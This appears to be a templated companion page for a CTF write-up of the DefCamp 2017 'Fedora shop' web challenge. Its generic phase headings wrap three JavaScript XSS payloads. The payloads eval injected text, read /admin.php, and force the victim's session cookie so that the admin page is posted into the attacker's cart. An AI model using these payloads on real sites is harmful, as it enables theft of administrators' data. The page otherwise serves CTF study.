# Fedora shop (Web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-15B8894A05732F1F`
> Repository: p4-team/ctf
> Original path: 2017-11-09-defcamp-final/fedora_shop/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-11-09-defcamp-final/fedora_shop/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2017 11 09 Defcamp Final
**Difficulty:** 

## Description

Public 2017 11 09 defcamp final write-up for Fedora shop (Web).

## Concept

Public 2017 11 09 defcamp final write-up for Fedora shop (Web).

## Objective

Reproduce the documented solution for Fedora shop (Web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```javascript
window.onload=function(){
        eval(document.getElementsByTagName('td')[15].innerText);
    };
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```javascript
xhr = new XMLHttpRequest();
xhr.open('GET','/admin.php');
xhr.onreadystatechange = function() {
    if(xhr.readyState === XMLHttpRequest.DONE){
        eval(document.getElementsByTagName('td')[14].innerText);
    }
};
xhr.send();
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```javascript
xhr = new XMLHttpRequest();
xhr.open('POST','/?action=add&code=wfedora',true);
xhr.withCredentials=true;
document.cookie='PHPSESSID=""" + session + """';
xhr.setRequestHeader('Content-Type','application/x-www-form-urlencoded');
xhr.send('quantity='+this.responseText);
```

## Source

- Repository: `p4-team/ctf`
- Path: `2017-11-09-defcamp-final/fedora_shop/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-11-09-defcamp-final/fedora_shop/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
